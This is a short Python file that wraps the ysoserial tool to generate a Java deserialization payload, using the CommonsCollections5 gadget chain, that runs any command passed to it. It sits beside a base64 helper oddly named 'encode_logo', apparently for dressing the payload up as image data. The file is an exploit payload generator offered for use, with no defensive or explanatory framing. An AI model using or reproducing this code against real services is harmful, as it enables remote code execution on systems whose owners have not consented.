import base64
import subprocess

def generate(command):
    gadget = "CommonsCollections5"
    return subprocess.check_output(["ysoserial", gadget, command])

def encode_logo(image):
    return base64.b64encode(image)
